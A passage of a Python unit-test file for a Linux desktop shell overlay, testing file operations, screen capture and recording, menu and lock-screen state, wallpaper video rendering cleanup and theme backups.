                with self.assertRaises(self.backend.Partly) as caught:
                    do()
                self.assertEqual((caught.exception.left, len(tried), self.names(self.desk / "Folder")), (files, 1, []))

    def test_what_is_no_file(self):
        (self.desk / "Folder").mkdir()
        os.mkfifo(self.desk / "pipe")
        (self.desk / "gone").symlink_to("nowhere")
        (self.desk / "folder link").symlink_to("Folder")
        with self.assertRaises(OSError):
            self.ops.perform({"operation": "duplicate", "paths": [str(self.desk / "pipe")]})
        self.ops.perform({"operation": "duplicate", "paths": [str(self.desk / "gone"), str(self.desk / "folder link")]})
        self.assertEqual([os.readlink(self.desk / name) for name in ("gone 2", "folder link 2")], ["nowhere", "Folder"])
        self.assertEqual(self.names(), ["Folder", "folder link", "folder link 2", "gone", "gone 2", "pipe"])

    def test_a_copy_never_replaces_a_file(self):
        source, target = Path(self.file("a", "new")), Path(self.file("b", "old"))
        links = OSError(self.backend.errno.EPERM, "no links on FAT")
        for link in ({"wraps": os.link}, {"side_effect": links}):
            with mock.patch.object(self.backend.os, "link", **link), self.assertRaises(FileExistsError):
                self.backend.copy_path(source, target)
        with mock.patch.object(self.backend.os, "link", side_effect=links):
            self.backend.copy_path(source, self.desk / "c")
        self.assertEqual((target.read_text(), (self.desk / "c").read_text(), self.names()), ("old", "new", ["a", "b", "c"]))

    def test_a_worker_that_is_ended_leaves_no_half_file(self):
        (self.desk / "Folder").mkdir()
        self.file("big")
        script = ("import sys, time; sys.path[:0] = [sys.argv[1] + '/quicklook', sys.argv[1] + '/desktop-files']; import backend, operations;"
                  "backend.copy_bytes = lambda i, o: (o.write(b'half'), o.flush(), print('copying', flush=True), time.sleep(30)); operations.main()")
        with subprocess.Popen([sys.executable, "-B", "-c", script, str(REPO / "overlay")], stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True) as worker:
            worker.stdin.write(json.dumps({"operation": "transfer", "paths": [str(self.desk / "big")], "destination": str(self.desk / "Folder")}) + "\n")
            worker.stdin.flush()
            self.assertEqual(worker.stdout.readline(), "copying\n")
            self.assertTrue(all(name.startswith(".") for name in self.names(self.desk / "Folder")), "hidden until it is complete")
            worker.terminate()
            worker.wait(10)
        self.assertEqual((self.names(self.desk / "Folder"), self.names()), ([], ["Folder", "big"]))

    def test_threads_stop_copying(self):
        self.addCleanup(self.backend.stopping.clear)
        self.backend.stopping.set()
        with self.assertRaises(self.backend.Stopped):
            self.backend.copy_path(Path(self.file("big")), self.desk / "copy")
        self.assertEqual((self.names(), self.backend._partial), (["big"], set()))

    def test_a_step_that_may_not_be_undone_does_not_block_the_others(self):
        self.ops.perform({"operation": "rename", "paths": [self.file("a")], "name": "A!"})
        self.ops.perform({"operation": "rename", "paths": [self.file("b")], "name": "B!"})
        with mock.patch.object(self.backend.os, "rename", side_effect=PermissionError(13, "Permission denied")):
            self.assertRaises(PermissionError, self.ops.perform, {"operation": "undo"})
            self.assertEqual(len(self.ops.undo_stack), 2, "it may be tried again")
            self.assertRaises(PermissionError, self.ops.perform, {"operation": "undo"})
        self.ops.perform({"operation": "undo"})
        self.assertEqual(self.names(), ["B!", "a"])

    def test_paste_without_files(self):
        nothing = subprocess.CompletedProcess([], 1, b"", b"No suitable type")
        with mock.patch.object(self.module.subprocess, "run", return_value=nothing):
            self.assertEqual(self.ops.perform({"operation": "paste", "destination": str(self.desk)}), [])


class Capture(unittest.TestCase):
    """overlay/capture/backend.py: what is ours in it."""

    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.home = Path(folder.name)
        for patch in (mock.patch.dict(os.environ, {"HOME": folder.name}), mock.patch.dict(sys.modules, {"PIL": mock.MagicMock()})):
            patch.start()
            self.addCleanup(patch.stop)
        self.module = load(REPO / "overlay/capture/backend.py", "capture_backend")
        self.worker = self.module.Worker(folder.name)
        self.worker.meta = {"monitor": "eDP-1"}
        self.config = {"videoDirectory": folder.name}
        self.events = []
        answers = {"hyprctl": '[{"name":"eDP-1","x":0,"y":0}]', "pactl": "device\n"}
        for name, stand_in in (("notify", mock.Mock()), ("output", lambda args: answers[args[0]]),
                               ("emit", lambda kind, **data: self.events.append((kind, data)))):
            patch = mock.patch.object(self.module, name, stand_in)
            patch.start()
            self.addCleanup(patch.stop)

    def program(self):
        program = mock.Mock(pid=1)
        program.poll.return_value = None
        program.wait.side_effect = lambda timeout=None: time.sleep(.05)
        return program

    def test_text_capture_asks_only_for_languages_that_are_installed(self):
        def languages(wanted, *installed):
            listing = "List of available tessdata (2):\n" + "".join(name + "\n" for name in installed)
            with mock.patch.object(self.module, "output", lambda args: listing):
                return self.module.ocr_languages(wanted)
        self.assertEqual([languages("eng+por", "eng", "osd"), languages("por+eng", "eng", "osd", "por"), languages("deu", "eng", "osd"),
                          languages("deu", "osd", "spa"), languages("eng, por", "eng", "por"), languages("", "eng"), languages("eng+por"), languages("eng+por+eng", "eng", "por")],
                         ["eng", "por+eng", "eng", "spa", "eng+por", "eng", "eng+por", "eng+por"])
        with mock.patch.object(self.module, "output", side_effect=FileNotFoundError):
            self.assertEqual(self.module.ocr_languages("eng+por"), "eng+por")

    def test_a_failed_conversion_leaves_the_video(self):
        source, mic = self.home / ".Recording.mp4", self.home / ".Recording-mic.wav"
        source.write_bytes(b"v" * 1000)
        mic.write_bytes(b"m")
        self.worker.recorder, self.worker.record_output = self.program(), self.home / "Recording.gif"
        self.worker.record_config = {"source": str(source), "mic": str(mic)}
        with mock.patch.object(self.module, "run", side_effect=subprocess.CalledProcessError(1, "ffmpeg")):
            self.worker.stop_record()
        self.assertEqual(sorted(p.name for p in self.home.iterdir()), ["Recording microphone.wav", "Recording.mp4"])
        self.assertEqual(self.events, [("saving", {}), ("recorded", {"path": str(self.home / "Recording.mp4")})])

    def test_a_name_that_hides_nothing(self):
        for template, name in ((".png", "Screenshot.png"), (" .hidden", "hidden.png"), ("", "Screenshot.png"), ("a/{w}", "a_3.png"), ("x.PNG", "x.png"), ("\u00f1" * 300, "\u00f1" * 110 + ".png")):
            self.assertEqual(self.module.filename({"filenameTemplate": template}, (3, 4), "region"), name, template)
        source = self.home / "source"
        source.write_bytes(b"x")
        for number in range(2):
            saved = Path(self.module.save_png(source, {"filenameTemplate": "\u00f1" * 300, "directory": str(self.home)}, "region"))
            self.assertEqual(saved.read_bytes(), b"x")
        self.assertTrue(saved.name.endswith("_1.png"))

    @unittest.skipUnless(importlib.util.find_spec("PIL"), "no Pillow")
    def test_a_photo_keeps_its_size_in_markup(self):
        for name in [n for n in sys.modules if n.split(".")[0] == "PIL"]:
            del sys.modules[name]
        from PIL import Image, ImageFilter
        self.module.Image, self.module.ImageFilter = Image, ImageFilter
        self.worker.root.mkdir(parents=True, exist_ok=True)
        photo = Image.new("RGBA", (4000, 3000), "red")
        photo.paste((0, 0, 0, 0), (0, 0, 2000, 3000))
        photo.save(self.home / "photo.png", compress_level=1)
        with mock.patch.object(self.module, "output", lambda _: '[{"name":"eDP-1","width":1920,"height":1080,"focused":true}]'), mock.patch.object(self.module, "interface_scale", lambda: 1):
            self.worker.edit_image({"path": str(self.home / "photo.png")})
        meta = self.events[-1][1]
        box, factor = meta["editSelection"], meta["factor"]
        x, y, w, h = (round(box[k] * factor) for k in "xywh")
        self.assertEqual((w, h), (4000, 3000))
        with Image.open(meta["path"]) as frame:
            self.assertEqual([frame.getpixel(at) for at in ((x + 5, y + 5), (x + w - 5, y + h - 5), (2, 2))], [(255, 255, 255), (255, 0, 0), (22, 22, 25)])

    def test_the_video_is_saved_when_the_shell_is_gone(self):
        source = self.home / ".Recording.mp4"
        source.write_bytes(b"v" * 1000)
        self.worker.recorder, self.worker.record_output = self.program(), self.home / "Recording.mp4"
        self.worker.record_config = {"source": str(source)}
        with mock.patch.object(self.module, "emit", side_effect=BrokenPipeError), self.assertRaises(BrokenPipeError):
            self.worker.stop_record()
        self.assertEqual([p.name for p in self.home.iterdir()], ["Recording.mp4"])
        self.module.notify.assert_called_once()

    def test_a_number_left_by_a_crash_stops_no_recording(self):
        self.worker.record_pidfile.parent.mkdir(parents=True)
        self.worker.record_pidfile.write_text(str(os.getpid()))
        with mock.patch.object(self.module.subprocess, "Popen", return_value=self.program()):
            self.worker.start_record([0, 0, 9, 9], self.config)
        self.worker.recorder = None
        self.assertEqual(self.events[0], ("recording", {}))

    def test_without_the_recorder_the_microphone_stops(self):
        mic = self.program()
        with mock.patch.object(self.module.subprocess, "Popen", side_effect=[mic, FileNotFoundError("wf-recorder")]):
            with self.assertRaises(FileNotFoundError):
                self.worker.start_record([0, 0, 9, 9], dict(self.config, recordSystemAudio=True, recordMic=True))
        mic.kill.assert_called_once()
        self.assertIsNone(self.worker.mic_recorder)

    def test_while_the_last_one_is_saved(self):
        import threading
        go = threading.Event()
        self.addCleanup(go.set)
        with mock.patch.object(self.worker, "stop_record", lambda: go.wait(5)):
            began = time.monotonic()
            self.worker.command({"action": "stopRecord"})
            self.assertLess(time.monotonic() - began, 2)
        self.worker.record_lock.acquire()
        with mock.patch.object(self.module.subprocess, "Popen", return_value=self.program()):
            self.assertRaises(ValueError, self.worker.start_record, [0, 0, 9, 9], self.config)

    def test_the_end_of_a_recording_leaves_the_next_one_alone(self):
        first, second = self.program(), self.program()
        with mock.patch.object(self.module.subprocess, "Popen", return_value=first), mock.patch.object(self.worker, "stop_record") as stop:
            self.worker.start_record([0, 0, 9, 9], self.config)
            self.worker.recorder = second
            time.sleep(.3)
            stop.assert_not_called()

    def test_an_error_nobody_expected_does_not_end_the_program(self):
        class DecompressionBombError(Exception):
            pass
        with mock.patch.object(self.module.Worker, "command", side_effect=[DecompressionBombError("huge"), None]) as command, \
                mock.patch.object(self.module.sys, "stdin", ["{}", "{}"]), mock.patch.object(self.module.ctypes, "CDLL"), \
                mock.patch.object(self.module.os, "getppid", return_value=5), mock.patch.object(self.module.signal, "signal"):
            self.module.main()
        self.assertEqual((command.call_count, self.events[-1]), (2, ("error", {"message": "huge"})))

    def test_the_end_of_the_shell_waits_for_the_video(self):
        import threading
        saved = threading.Event()

        def save(worker):
            if worker.record_lock.acquire(blocking=False):
                time.sleep(.3)
                saved.set()
                worker.record_lock.release()
        with mock.patch.object(self.module.Worker, "stop_record", save), mock.patch.object(self.module.sys, "stdin", ['{"action": "stopRecord"}']), \
                mock.patch.object(self.module.ctypes, "CDLL"), mock.patch.object(self.module.os, "getppid", return_value=5), \
                mock.patch.object(self.module.signal, "signal") as handler:
            self.module.main()
        self.assertTrue(saved.is_set())
        self.assertEqual(handler.call_args.args, (self.module.signal.SIGTERM, self.module.signal.SIG_IGN))


class AppMenuBroker(unittest.TestCase):
    def module(self):
        errors = type("Error", (Exception,), {})
        gi = mock.Mock(repository=mock.Mock(GLib=mock.Mock(Error=errors)))
        with mock.patch.dict(sys.modules, {"gi": gi, "gi.repository": gi.repository}):
            return load(SERVICES / "appmenu-broker.py", "appmenu_broker")

    def test_back_to_the_same_app(self):
        registrar = self.module().Registrar.__new__(self.module().Registrar)
        registrar.last, seen = "the menus of the app before", []
        registrar.refresh = lambda: seen.append((registrar.pid, registrar.last))
        registrar.command({"focus": 7})
        self.assertEqual(seen, [(7, None)])

    def test_lines_that_come_together(self):
        module = self.module()
        registrar = module.Registrar.__new__(module.Registrar)
        registrar.unread, seen = b"", []
        registrar.command = lambda data: seen.append(data["focus"])
        out, into = os.pipe()
        with os.fdopen(out) as stdin, os.fdopen(into, "wb", 0) as pipe, mock.patch.object(module.sys, "stdin", stdin):
            for text, wanted in ((b'{"focus":1}\n{"focus":2}\n{"foc', [1, 2]), (b'us":3}\nno\n{"focus":4}\n', [1, 2, 3, 4])):
                pipe.write(text)
                self.assertTrue(registrar.stdin(None, None))
                self.assertEqual(seen, wanted)


class LateRecording(unittest.TestCase):
    def test_a_saved_video_leaves_an_open_editor_alone(self):
        source = (SERVICES / "CaptureState.qml").read_text(encoding="utf-8")
        chain = re.search(r'if\(event\.type==="recorded"\)\{.*\}', source)[0]
        end = re.search(r'if\(event\.type==="error"\)\{.*\}', source)[0]
        with tempfile.TemporaryDirectory() as folder:
            Path(folder, "none.js").write_text("")
            for text, event in ((chain, {"type": "recorded", "path": "/v.mp4"}), (end, {"type": "error", "message": "no", "recording": False})):
                for opened in (True, False):
                    state = js("none.js", f"""(()=>{{const root={{opened:{json.dumps(opened)},busy:false,recording:true,resultTitle:"",error(){{}},abort(){{this.opened=false}}}},
                        event={json.dumps(event)};(()=>{{{text}}})();return [root.opened,root.recording,root.resultTitle]}})()""", folder=Path(folder))
                    self.assertEqual(state, [opened, False, "Recording saved" if event["type"] == "recorded" and not opened else ""])


    def test_the_clock_stops_while_the_video_is_made(self):
        source = (SERVICES / "CaptureState.qml").read_text(encoding="utf-8")
        chain = re.search(r'if\(event\.type==="saving"\).*', source)[0]
        seconds = re.search(r"recordSeconds:(.*)", source)[1]
        self.assertEqual(run_qml(f"""const recordClock = {{date: new Date(99000)}}; const event = {{type: "saving"}};
const root = {{recordingEnded: 0}}; const recordingSince = 9000, recording = true; Date.now = () => 21000;
const seconds = () => {{ const recordingEnded = root.recordingEnded; return {seconds} }}; const before = seconds(); {chain}""",
                                 "[before, seconds()]"), [90, 12])


class LockedWithHyprlock(unittest.TestCase):
    def capture(self, state, then):
        source = (SERVICES / "CaptureState.qml").read_text(encoding="utf-8")
        lock = re.search(r"onLockedChanged:(.*)", source)[1]
        prepared = re.search(r'else if\(event\.type==="prepared"\)(\{.*\})', source)[1]
        return run_qml(f"""const sent = [], root = Object.assign({{enabled: true, locked: false, opened: false, busy: false, scrolling: false, cameraOpened: false, workerReady: true, recording: false,
    restartReady: true, pins: [1], frame: {{}}, captured() {{}}, send: d => sent.push(d.action)}}, {state}), worker = {{running: true}}, restart = {{restart: () => sent.push("killed")}}, screen = {{}};
const prepared = () => {{ const event = {{session: 1}}; {prepared} }};
with (root) {{ {qml("services/CaptureState.qml", "cancel", "open", "prepare").replace("root.prepare =", "const unused =")}; root.prepare = () => sent.push("prepare");
    const onLock = () => {{ {lock} }}; {then} }}""", "[sent, root.opened, root.busy, root.pins.length]")

    def test_what_is_chosen_ends_and_what_runs_goes_on(self):
        lock = "root.locked = true; onLock();"
        self.assertEqual(self.capture("{opened: true}", lock), [["cancel"], False, False, 1])
        self.assertEqual(self.capture("{recording: true}", lock), [[], False, False, 1])
        self.assertEqual(self.capture("{busy: true}", lock), [[], False, True, 1], "a picture on its way is saved")
        self.assertEqual(self.capture("{}", lock + "root.open('region');"), [[], False, False, 1])
        self.assertEqual(self.capture("{busy: true, locked: true}", "prepared();"), [["cancel"], False, False, 1])
        self.assertEqual(self.capture("{busy: true}", "prepared();"), [[], True, False, 1])

    def test_the_lock_leaves_the_capture_service_on(self):
        source = (REPO / "overlay/capture/CaptureIntegration.qml").read_text(encoding="utf-8")
        self.assertIn('property:"enabled";value:root.enabled}', source)
        self.assertIn('property:"locked";value:root.locked}', source)

    def test_hyprlock_counts_as_locked(self):
        source = (REPO / "overlay/ui/lockscreen/LockScreen.qml").read_text(encoding="utf-8")
        self.assertIn("locked:_sessionLocked || hyprlocked", source)
        # That file is the one of the script.
        self.assertIn('"/quickintosh-lock-active"', source)
        self.assertIn('touch "$RUNTIME/quickintosh-lock-active"', (REPO / "hypr/lock-screen.sh").read_text(encoding="utf-8"))
        answer = re.search(r"if \((/.*/)\.test\(text\)\)", source)[1]
        self.assertEqual(run_qml(f"const said = t => {answer}.test(t);", """['{"locked": false}', '{\\n    "locked": true\\n}', ''].map(said)"""), [True, False, False])


class Submenus(unittest.TestCase):
    def test_without_room_on_the_right_it_opens_on_the_left(self):
        code = "const root = {{xPos: {x}, parentX: {parent}}};\n" + qml("ui/topbar/menubar/globalmenu/PopupMenu.qml", "placeX").replace("{", "{{").replace("}", "}}")
        place = lambda x, parent, width=240: run_qml(code.format(x=x, parent=parent), f"root.placeX({width}, 1280)")
        self.assertEqual(place(300, 60), 300)
        self.assertEqual(place(1270, 1030), 792, "beside its parent")
        self.assertEqual(place(1200, -1), 1030, "a menu of the bar moves in")
        self.assertEqual(place(1100, 100), 1030, "no room on either side")


class Restarts(unittest.TestCase):
    """The shell starts a helper program again that has ended."""

    def test_after_an_exit(self):
        for name, wanted in (("NativeAppMenus", r"onExited:\{[^\n]*again\.restart\(\)"), ("MonitorState", r"onExited:code=>\{[^\n]*again\.start\(\)"),
                             ("QuickLookState", r"onExited:\{[^\n]*root\.saving=false;[^\n]*retry\.restart\(\)")):
            self.assertRegex((SERVICES / f"{name}.qml").read_text(encoding="utf-8"), wanted, name)


class WallpaperVideos(unittest.TestCase):
    def test_one_that_is_stopped_leaves_nothing(self):
        with tempfile.TemporaryDirectory() as folder:
            home = Path(folder)
            (home / "bin").mkdir()
            (home / "wallpaper_cache.py").write_text("hit = lambda target: False\n")
            for name, text in (("ffprobe", 'echo \'{"streams":[{"width":4000,"height":3000}]}\''),
                               ("ffmpeg", 'for o; do :; done; echo part > "$o"; echo $$ > "$HOME/started"; exec sleep 20')):
                (home / "bin" / name).write_text(f"#!/bin/sh\n{text}\n")
                (home / "bin" / name).chmod(0o755)
            (home / "v.mp4").write_text("v")
            cache = home / ".cache/quickintosh/wallpaper-render"
            env = dict(os.environ, HOME=folder, XDG_CACHE_HOME=str(home / ".cache"), PYTHONPATH=folder, PATH=f"{home / 'bin'}:{os.environ['PATH']}")
            for sign in ("TERM", "KILL", "TERM"):  # after KILL, what is left goes the next time
                (home / "started").unlink(missing_ok=True)
                program = subprocess.Popen([sys.executable, REPO / "overlay/tools/wallpaper-video-render.py"], env=env,
                                           stdin=subprocess.PIPE, stdout=subprocess.DEVNULL, text=True)
                program.stdin.write(json.dumps({"source": str(home / "v.mp4"), "height": 720}) + "\n")
                program.stdin.flush()
                for _ in range(200):
                    if (home / "started").exists() and (home / "started").read_text().strip():
                        break
                    time.sleep(.05)
                converter = int((home / "started").read_text())
                program.send_signal(getattr(signal, f"SIG{sign}"))
                program.wait(10)
                program.stdin.close()
                left = list(cache.glob("*.mp4"))
                if sign == "KILL":
                    os.kill(converter, signal.SIGKILL)
                    self.assertEqual(len(left), 1)
                else:
                    self.assertEqual(left, [])
                    for _ in range(100):  # Z: ended, and a busy system has not cleared it away yet
                        running = subprocess.run(["ps", "-o", "stat=", "-p", str(converter)], capture_output=True, text=True).stdout.strip()
                        if running[:1] in ("", "Z"):
                            break
                        time.sleep(.05)
                    self.assertIn(running[:1], ("", "Z"))


class ThemeBackups(unittest.TestCase):
    def test_only_the_newest_stay(self):
        with tempfile.TemporaryDirectory() as folder:
            home = Path(folder).resolve()
            state, source, themer = home / ".local/state/quickintosh/theming", home / "src", home / "src/Scripts/python/src/theming"
            for path in (home / "bin", home / ".config/noctalia-legacy", home / ".cache/noctalia-legacy", home / ".config/kitty", source / "Assets/Templates", themer):
                path.mkdir(parents=True)
            (home / "bin/quickintosh-desktop-profile").write_text("#!/bin/sh\n")
            (home / "bin/quickintosh-desktop-profile").chmod(0o755)
            (home / "media_palette.py").write_text("palette_image = lambda image, folder: image\n")
            (home / ".config/noctalia-legacy/settings.json").write_text('{"templates": {"activeTemplates": [{"id": "kitty", "enabled": true}]}}')
            (source / "Assets/Templates/kitty.conf").write_text("x")
            (home / ".config/kitty/out.conf").write_text("mine")
            (home / ".cache/noctalia-legacy/theming.dynamic.toml").write_text(
                f'[templates.kitty]\ninput_path="{source}/Assets/Templates/kitty.conf"\noutput_path="{home}/.config/kitty/out.conf"\n')
            (themer / "template-processor.py").write_text("")
            (home / "w.png").write_text("w")
            for n in range(1, 9):
                (state / f"backup-2025010{n}-000000").mkdir(parents=True)
                os.utime(state / f"backup-2025010{n}-000000", (n, n))
            os.rename(state / "backup-20250108-000000", state / "backup-29990108-000000")  # the clock was wrong
            (state / "backup-mine").mkdir()
            done = subprocess.run([sys.executable, REPO / "overlay/theming/apply.py", source, home / "w.png", "dark"], capture_output=True, text=True, timeout=30,
                                  env=dict(os.environ, HOME=str(home), PYTHONPATH=str(home), PATH=f"{home / 'bin'}:{os.environ['PATH']}"))
            names = sorted(p.name for p in state.glob("backup-*"))
            self.assertEqual((names[:4], names[5:]), ([f"backup-2025010{n}-000000" for n in (1, 5, 6, 7)], ["backup-29990108-000000", "backup-mine"]), done.stderr)
            self.assertEqual((state / names[4] / "0").read_text(), "mine")


class WallpaperNames(unittest.TestCase):
    def test_a_name_that_is_not_utf8(self):
        with mock.patch.dict(sys.modules, wallpaper_cache=mock.Mock()):
            module = load(REPO / "overlay/tools/wallpaper-library.py", "wallpaper_library")
        odd = module.thumbnail_path({"path": os.fsdecode(b"/tmp/a\xf1o.png"), "version": "1:1"}, "/tmp")
        self.assertEqual(odd.suffix, ".jpg")


if __name__ == "__main__":
    unittest.main()
